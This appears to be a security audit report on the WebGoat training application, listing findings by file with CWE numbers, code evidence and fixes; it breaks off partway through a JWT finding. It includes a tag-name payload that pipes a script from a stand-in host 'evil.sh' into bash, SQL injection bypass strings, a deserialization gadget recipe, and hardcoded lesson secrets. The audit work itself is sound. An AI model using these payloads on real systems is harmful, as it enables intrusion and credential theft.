
## .github/workflows/build.yml

### [LOW] Third-party GitHub Actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/build.yml:29-31`
- **CWE**: CWE-829
- **Evidence**:
```yaml
            -   name: Pre-commit checks
                uses: pre-commit/action@v3.0.1
            -   name: pre-commit-c-lite
                uses: pre-commit-ci/lite-action@v1.2.0
                if: always()
```
- **Explanation**: The third-party actions `pre-commit/action` and `pre-commit-ci/lite-action` are referenced by mutable tags rather than full commit SHAs. If the upstream repositories (or the accounts owning them) are compromised, the tag can be repointed to malicious code that then executes in this workflow with access to the repository checkout and the job's `GITHUB_TOKEN`. Because this workflow runs on every push to `main` and on pull requests, a poisoned action version could tamper with the repository or exfiltrate code. GitHub's security hardening guidance recommends pinning third-party actions to a full-length commit SHA. (Note: `actions/checkout` and `actions/setup-python` are first-party GitHub actions, so their exposure is lower, though pinning them is still best practice.)

### [LOW] Workflow does not restrict default `GITHUB_TOKEN` permissions
- **File**: `.github/workflows/build.yml:13-47`
- **CWE**: CWE-250
- **Evidence**:
```yaml
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
```
- **Explanation**: No top-level or job-level `permissions:` block is defined, so the jobs run with the repository's default `GITHUB_TOKEN` permissions. If the repository (or organization) default is set to permissive read/write, the token available to every step — including the third-party actions above — can modify workflow files, releases, or repository contents if a step is compromised. Explicitly declaring least-privilege permissions (e.g., `permissions: contents: read`) limits the blast radius of a compromised action or dependency.

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in workflow `run` step
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78 (OS Command Injection)
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `${{ github.ref_name }}` is interpolated directly into a `run:` shell script before execution. Git tag names may contain shell metacharacters such as `$`, `(`, `)`, backticks, `;`, `|` and `&` (they only forbid spaces, `~ ^ : ? * [ \` and `..`). Anyone with write access to the repository can push a tag named e.g. `v$(curl http://evil.sh/pwn.sh|bash)` matching the `v*` trigger. The injected command executes on the `ubuntu-latest` runner with the workflow's permissions (`contents: write`), letting the attacker steal `secrets.GITHUB_TOKEN` and `secrets.DOCKERHUB_TOKEN` (exposed to later steps via `${{ secrets.* }}`), tamper with the release artifacts, or push malicious Docker images to `webgoat/webgoat` (DockerHub credentials are passed to `docker/login-action` in the same job). The tainted value also flows into `GITHUB_ENV` and is re-interpolated at line 30 (`-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`) and lines 117/124, extending the injection surface. The safe fix is to pass the value through an environment variable (`env: TAG: ${{ github.ref_name }}`) instead of direct interpolation.

### [LOW] Third-party actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Component / Supply-Chain Weakness)
- **Evidence**:
```
        - name: "Create release"
          uses: softprops/action-gh-release@v3
```
```
        - name: Push the changes to new branch
          uses: devops-infra/action-commit-push@v1.5.0
```
```
        - name: Create PR
          uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: These third-party actions are referenced by mutable branch/version tags. If the upstream repository or the tag is compromised (or the maintainer repoints the tag), arbitrary code runs in this workflow, which holds `contents: write` / `pull-requests: write` and DockerHub publish credentials. Since this pipeline signs releases and pushes public Docker images, a poisoned action yields a direct supply-chain compromise. Pin the actions to a full commit SHA (as is effectively done for the first-party `./.github/actions/java-setup`) to make the dependency immutable.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (insecure deserialization / RCE)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
  112      <xstream.version>1.4.5</xstream.version>
...
  146        <dependency>
  147          <groupId>com.thoughtworks.xstream</groupId>
  148          <artifactId>xstream</artifactId>
  149          <version>${xstream.version}</version>
  150        </dependency>
...
  333      <dependency>
  334        <groupId>com.thoughtworks.xstream</groupId>
  335        <artifactId>xstream</artifactId>
  336      </dependency>
```
- **Explanation**: XStream 1.4.5 is a 2013-era release that predates the security-hardening introduced in XStream 1.4.18, which enabled the default deny-list (security framework) for deserialization. With 1.4.5, XStream's default configuration allows arbitrary type instantiation while unmarshalling XML, making it vulnerable to a family of remote code execution vulnerabilities (e.g., CVE-2021-21344, CVE-2021-21345, CVE-2021-21346, CVE-2021-29505, CVE-2022-40151). If any code path in the application feeds attacker-controlled XML into `XStream.fromXML()` (as WebGoat's insecure-deserialization lessons do), an attacker can craft a serialized object graph (dynamic-proxy/gadget chains) that executes arbitrary commands or code on the server. The library is declared as a compile-scope runtime dependency, so it ships inside the packaged application. Upgrade to XStream >= 1.4.20 (which enables the default security framework) or explicitly configure a `security.framework` allow-list if the vulnerable version must be retained for lesson purposes.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization Leading to Command Execution (Gadget in `readObject`)
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502
- **Evidence**:
```java
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes attacker-controlled logic during deserialization. `readObject()` is invoked automatically whenever an instance of this class is deserialized (e.g., from a user-supplied session, cookie, message, or file containing a base64/serialized Java object). An attacker crafts a serialized `VulnerableTaskHolder` with `taskAction` set to a command string starting with `sleep` or `ping` and shorter than 22 characters (e.g., `ping <attacker-host>` or `sleep 20`), sets `requestedExecutionTime` within the valid 10-minute window to bypass the freshness check, and supplies the serialized blob to the application. During deserialization, `Runtime.getRuntime().exec(taskAction)` executes the attacker-controlled command on the server, with output logged. This makes the class a deserialization gadget enabling remote command execution (limited to short commands — e.g., network probing, resource exhaustion via long sleeps — but still server-side code execution triggered purely by deserializing data). The correct fix is to make `readObject` perform no logic beyond `defaultReadObject` (or use a safe deserialization filter such as `ObjectInputFilter`), and never execute commands derived from deserialized fields.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-256 (Unprotected Storage of Credentials) / CWE-261 (Weak Encoding for Password)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — passwords are stored in the user database in cleartext and compared with a plain `equals`. Anyone who obtains the user store (SQL injection elsewhere, database backup, log leakage) immediately recovers every user's plaintext password, and the same credentials are frequently reused elsewhere. Spring Security explicitly deprecated and marked this class as insecure. A strong adaptive hash such as `BCryptPasswordEncoder` or `Argon2PasswordEncoder` must be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: The application uses cookie-based form login with `JSESSIONID` sessions, yet CSRF protection is disabled for every route. An attacker can host a page that submits a cross-origin form/POST to any authenticated endpoint (state-changing lesson endpoints, profile actions, `/mail`, admin actions if the victim is an admin) and the browser will attach the victim's session cookie, executing the action without the attacker knowing the CSRF token — because no token is required at all. Note that line 70 even relies on session invalidation at logout, showing session cookies are the auth mechanism, which makes the disabled CSRF filter directly exploitable.

### [MEDIUM] All security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure) / CWE-1021 (Improper Restriction of Rendered UI Layers or Frames)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes all of Spring Security's default protective headers: `X-Frame-Options`/`frame-ancestors` (clickjacking), `X-Content-Type-Options: nosniff` (MIME sniffing → stored-script execution via user-uploaded content), `Cache-Control` on authenticated responses (sensitive page caching on shared machines), and any CSP. This weakens defense-in-depth across the whole application and enables clickjacking of authenticated actions. Headers should be explicitly configured rather than disabled wholesale.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-16 (Incorrect Permission Assignment for Critical Resource) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
.requestMatchers(
    "/favicon.ico",
    "/css/**",
    ...
    "/actuator/**")
  .permitAll()
```
- **Explanation**: The entire `/actuator/**` path is `permitAll()`. Depending on which actuator endpoints are enabled, an unauthenticated attacker can retrieve environment variables and configuration (frequently including DB credentials and secrets via `/actuator/env`), heap dumps containing session data and in-memory secrets (`/actuator/heapdump`), application routes (`/actuator/mappings`), and in some setups even shut down the application (`/actuator/shutdown`) or modify log levels to hide traces. Actuator endpoints should require an admin authority, and only health should be public if at all.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: any user can delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The endpoint takes no `Authentication` parameter and performs no ownership check; it calls `deleteAll()` on the whole repository. Any user (or any session permitted to reach `/mail`) can issue `DELETE /mail` and wipe the mailbox of every user in the system, destroying other users' data — including lesson emails needed by other concurrently active users. The correct behavior is to delete only the mail belonging to the authenticated user (e.g. `mailboxRepository.deleteByRecipient(username)`).

### [MEDIUM] Email spoofing: arbitrary sender/recipient on mail creation
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-290 (Authentication Bypass by Spoofing)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The entire `Email` object — including sender, recipient, title, and body — is deserialized directly from the request body with no validation that the authenticated user owns the sender address or is authorized to send to the recipient. Any authenticated user can forge an email appearing to come from any address (e.g. an administrator's or a trusted service's address) and deliver it to any other user's mailbox, where it is rendered in the mailbox view. This enables user-to-user phishing/social-engineering inside the application and undermines any lesson or feature that relies on the authenticity of a mail's sender. Only the `time` field is server-controlled; all security-relevant fields are client-supplied.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username concatenation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username, which is attacker-controlled input supplied at registration (`addUser` → `createLessonsForUser`), is concatenated directly into a DDL statement executed via `JdbcTemplate.execute` with no sanitization or parameterization (DDL cannot use bind parameters anyway). A username such as `foo"; DROP ALL SCHEMA ... --` or one that closes the quoted identifier and appends arbitrary SQL breaks out of the `CREATE SCHEMA` statement and executes attacker-chosen SQL against the database, leading to destruction or exfiltration of data from any user's schema. The only safe fix is validating the username against a strict allowlist (e.g., `^[a-zA-Z0-9_-]+$`) before it ever reaches this sink — which this code does not do.

### [HIGH] Passwords stored and reset in plain text
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```java
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
 ...
  public void resetPassword(String username, String newPassword) {
    ...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The code explicitly documents that `NoOpPasswordEncoder` is used and that the new password is persisted "as-is", i.e., unhashed. The same applies to `addUser` (line 47), which saves the raw password. Anyone who obtains read access to the user table (via the SQL injection above, a backup, a log dump, or a database compromise) recovers every user's cleartext credential, and since users commonly reuse passwords, this leaks credentials valid on other systems. Passwords must be hashed with a adaptive KDF such as BCrypt/Argon2 before persistence.

### [MEDIUM] Password reset performs no authorization check
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94`
- **CWE**: CWE-862
- **Evidence**:
```java
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: The method resets the password of any named user based solely on the supplied `username`, with no verification that the caller is the account owner, has completed a token-based reset flow, or holds an admin role. If this service method is reachable from a controller without an explicit server-side authorization check, any authenticated (or potentially unauthenticated) user can take over arbitrary accounts — including administrative ones — by invoking the reset with the victim's username and a password of their choosing. Account takeover of arbitrary users is the direct impact.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via missing key checks in security-question verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63-75`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
```
- **Explanation**: The verification logic only validates an answer when the corresponding key (`secQuestion0` / `secQuestion1`) is present in the submitted map. The only constraint on the input is that the map must contain exactly two entries (line 59). An attacker who knows the target `userId` can therefore submit any two arbitrary keys with arbitrary values, e.g. `{"secQuestion2": "anything", "secQuestion3": "anything"}`. Both `containsKey` guards evaluate to false, both validation blocks are skipped, and `verifyAccount` returns `true`, bypassing the security-question challenge entirely. This allows an attacker to pass account verification (and whatever account-recovery/privilege action it gates) without knowing the answers, i.e. a complete bypass of the knowledge-based authentication factor. Additionally, the `userId` parameter is never used to look up the questions being checked — the answers are always compared against the hardcoded store for user `1223445` — so verification is not bound to the account being accessed, compounding the broken access control (CWE-639).

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query allowing authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the SQL query is built by concatenating user-controlled input (`username_login` and `password_login`) directly into the query string, defeating the purpose of parameterization. Since line 39 requires `username_login` to be exactly `Larry`, an attacker can bypass authentication by supplying `password_login` = `' OR '1'='1` (or `anything' OR 1=1 --`). The resulting query becomes `select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1'`, which always matches, so `resultSet.next()` succeeds and the endpoint returns the challenge flag (line 53) without knowing the real password. The fix is to use a parameterized query with `?` placeholders and `statement.setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key generation with weak public exponents (e = 3, 5, 17, 257)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-42`
- **CWE**: CWE-326
- **Evidence**:
```java
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key-pair generator randomly selects a public exponent from the Fermat primes list, which includes cryptographically weak exponents such as 3, 5, 17, and 257. Keys generated with a small public exponent are vulnerable to well-known attacks: with e = 3 and deterministic or improperly validated PKCS#1 v1.5 padding, signature forgery becomes feasible (Bleichenbacher's e=3 signature forgery against verifiers that do not fully validate the padding/DER structure), and small-exponent RSA is susceptible to low-exponent attacks (e.g., Håstad's broadcast attack when the same message is protected under multiple keys, and cube-root recovery of under-padded messages). Any consumer of `generateKeyPair()` may silently receive an e=3 key, degrading the security of signatures produced by `signMessage`/verified by `verifyMessage`. The exponent should be fixed to a safe value (typically 65537) rather than randomly chosen from a list that includes weak values.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [LOW] Unsalted MD5 hashing of secrets (weak cryptography)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint computes an unsalted MD5 digest of a secret and returns the hash to the client. MD5 is cryptographically broken and unsuitable for hashing secrets/passwords; combined with the very low-entropy secret space (`SECRETS` contains only 5 dictionary passwords at line 28), any attacker who obtains a hash can recover the plaintext instantly via a rainbow table or by hashing all 5 candidates. Note that this is an intentional lesson endpoint in WebGoat and the "secrets" are not real credentials, so real-world impact is limited — hence LOW severity. In production code, password hashing must use a slow, salted KDF such as Argon2, bcrypt, or PBKDF2.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Unsafe Deserialization of Attacker-Controlled Input (RCE gadget execution)
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The `token` request parameter is fully attacker-controlled; it is Base64-decoded and passed directly to `ObjectInputStream.readObject()` with no allow-list, look-ahead deserialization filter, or `ObjectInputFilter`. The type check (`instanceof VulnerableTaskHolder`) occurs *after* deserialization, which is ineffective: the gadget's malicious logic (e.g., `VulnerableTaskHolder` invokes `Runtime.exec()` on the deserialized `task` string, and any other gadget class on the classpath fires during `readObject()` itself) executes before the check ever runs. An attacker can craft a serialized payload to execute arbitrary OS commands on the server with the privileges of the application, resulting in remote code execution. The subsequent delay-based timing check (`delay > 7000` / `delay < 3000`) is only used for lesson grading and provides no security control. The `InvalidClassException`/`IllegalArgumentException` catch blocks likewise do not mitigate the underlying deserialization of untrusted data.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable, enumerable session IDs (weak session identifier generation)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-32`
- **CWE**: CWE-344 (Use of Invariant Value in a Security Context) / CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
public static final Supplier<Authentication> AUTHENTICATION_SUPPLIER =
    () -> Authentication.builder().id(GENERATE_SESSION_ID.get()).build();
```
- **Explanation**: Session identifiers are generated as a monotonically incrementing counter (`++id`) concatenated with the current epoch timestamp in milliseconds, seeded from a non-cryptographic `java.util.Random`. Neither component is secret: an attacker who obtains one legitimate session ID learns the counter value, and can then brute-force neighboring counter values combined with timestamps in the expected range (the timestamp is trivially guessable within seconds). Since `authenticate()` grants access whenever the supplied ID is present in the `sessions` queue (lines 40-44), an attacker can hijack other users' sessions by iterating over predictable IDs — a classic session hijacking weakness. Session IDs must be generated with a CSPRNG (e.g., `SecureRandom`) with at least 64+ bits of entropy and no enumerable structure.

### [HIGH] Authentication granted without credentials via probabilistic "auto-login"
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:50-61`
- **CWE**: CWE-287 (Improper Authentication) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
    authorizedUserAutoLogin();

    return authentication;
  }

  protected void authorizedUserAutoLogin() {
    if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
      Authentication authentication = AUTHENTICATION_SUPPLIER.get();
      authentication.setAuthenticated(true);
      addSession(authentication.getId());
    }
  }
```
- **Explanation**: On any authentication attempt that does not present a valid session ID, the provider invokes `authorizedUserAutoLogin()`, which with 25% probability (`nextDouble() >= 0.75`) creates a new session and marks it `authenticated(true)` without any credential check. An unauthenticated attacker can simply repeat requests (e.g., sending an empty or invalid session ID) and will be logged in — as a session that is also added to the shared `sessions` queue — after an expected ~4 attempts. This is a complete bypass of the authentication control: broken authentication allowing unauthorized access.

### [MEDIUM] Session IDs accepted as authentication token without integrity/binding checks
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40-44`
- **CWE**: CWE-613 (Insufficient Session Expiration) / CWE-384 (Session Fixation)
- **Evidence**:
```java
  if (StringUtils.isNotEmpty(authentication.getId())
      && sessions.contains(authentication.getId())) {
    authentication.setAuthenticated(true);
    return authentication;
  }
```
- **Explanation**: The sole authentication check is membership of the client-supplied ID string in a shared, application-scoped queue of at most 50 IDs. There is no binding of the session ID to a user, no signature/HMAC, no expiration, and no regeneration on login. Combined with the capped FIFO queue (`MAX_SESSIONS = 50`), any attacker who learns or guesses one of the 50 live IDs (which are predictable, see the other finding) is fully authenticated as that session. Additionally, a client can fixate any ID string on the unauthenticated path (line 46-48 keeps a supplied invalid ID) and wait for it to become valid or collide with a live entry. Sessions should be bound to the authenticated principal, cryptographically protected, expired, and rotated on authentication.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference – missing authorization on profile modification (IDOR)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an attacker-controlled `userId` path variable and a JSON body containing `color` and `role`, and applies the update without ever verifying that the target `userId` belongs to (or is writable by) the authenticated user — the `authUserId` value is read from the session but is only used to decide which success/failure message to return, never to enforce an authorization check. Any authenticated user can therefore send `PUT /IDOR/profile/<victimUserId>` with an arbitrary body (e.g. `{"userId":"someOtherUser","role":0,"color":"red"}`) and modify another user's profile, including changing the victim's role. Since the modified profile (with the attacker-chosen role) is persisted in the session (`userSessionData.setValue("idor-updated-other-profile", ...)`), this constitutes a broken access control / privilege escalation flaw: horizontal privilege escalation (editing another user's data) combined with vertical escalation (setting a lower role value, which the code treats as more privileged). Impact: unauthorized modification of other users' profile data and role assignments.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference / Broken Access Control on user profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-62`
- **CWE**: CWE-639
- **Evidence**:
```java
UserProfile requestedProfile = new UserProfile(userId);
// secure code would ensure there was a horizontal access control check prior to dishing up
// the requested profile
if (requestedProfile.getUserId() != null
    && requestedProfile.getUserId().equals("2342388")) {
  return success(this)
      .feedback("idor.view.profile.success")
      .output(requestedProfile.profileToMap().toString())
      .build();
```
- **Explanation**: The endpoint takes an attacker-controlled `userId` path variable and fetches the corresponding `UserProfile` without ever verifying that the requesting session is authorized to view that profile. The only checks are that the session is authenticated as "tom" and that the requested ID differs from the session's own `authUserId` — the code then happily serves the profile of user `2342388` (and would serve any other profile if the hardcoded comparison were removed). An authenticated user can enumerate other users' IDs (e.g., by incrementing IDs) and read their profile data, a classic horizontal privilege escalation. The code comment itself confirms the missing horizontal access-control check. Exploitation requires only a valid session and knowledge/guessing of another user's ID; the impact is unauthorized disclosure of other users' profile information.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The user account password (`PASSWORD`) and the HMAC secret used to sign all JWTs (`JWT_PASSWORD`) are hardcoded in the source. Anyone with access to the codebase, a build artifact, or a decompiled JAR obtains the signing key, allowing them to forge arbitrarily signed JWTs for any user (including tokens with arbitrary `user`/`admin` claims) that will be accepted by both `checkout` and `newToken`. The hardcoded login password also enables authentication bypass on `/JWT/refresh/login`. Secrets must be provisioned externally (e.g., environment/secret manager) and rotated.

### [MEDIUM] Access tokens issued without expiration (no `exp` claim)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```java
String token =
    Jwts.builder()
        .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The JWT builder never calls `setExpiration()`, so the issued access tokens have no `exp` claim and never expire. Combined with the future-dated `iat` (10 days ahead), any leaked access token remains valid indefinitely and cannot be invalidated by the server (no revocation list exists for access tokens). A stolen token grants permanent access to `/JWT/refresh/checkout` and `/JWT/refresh/newToken` until the signing key is rotated. Tokens should carry a short-lived `exp` and be validated accordingly.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] JWT signed with hardcoded, low-entropy dictionary secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HS256 signing key is derived from a fixed, in-source dictionary of only 5 English words, base64-encoded. The effective keyspace is 5 candidates (plus trivial base64 transformations), so an attacker who obtains any valid token (e.g., from `/JWT/secret/gettoken`) can brute-force the secret offline in milliseconds. With the secret known, the attacker can forge arbitrary JWTs — including a token with `username=WebGoat` that passes the check at line 70 — achieving full authentication bypass for any user/role claim. Secrets used for signature verification must be high-entropy, randomly generated, and stored outside source code (e.g., vault/environment configuration).

### [LOW] Insecure random number generator used for security-relevant secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is not cryptographically secure; its output is predictable from a small number of observed outputs. Any security decision based on this value (which secret protects the JWT) can be predicted or reconstructed by an attacker. A `SecureRandom` instance should be used for any security-relevant randomness.

### [LOW] Verbose exception message returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser is reflected back in the HTTP response. Parser exceptions can disclose internal implementation details (library version-specific messages, key handling details, claim parsing internals) that help an attacker craft forged tokens or fingerprint the exact jjwt configuration. A generic error should be returned to the client, with the detailed exception logged server-side only.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
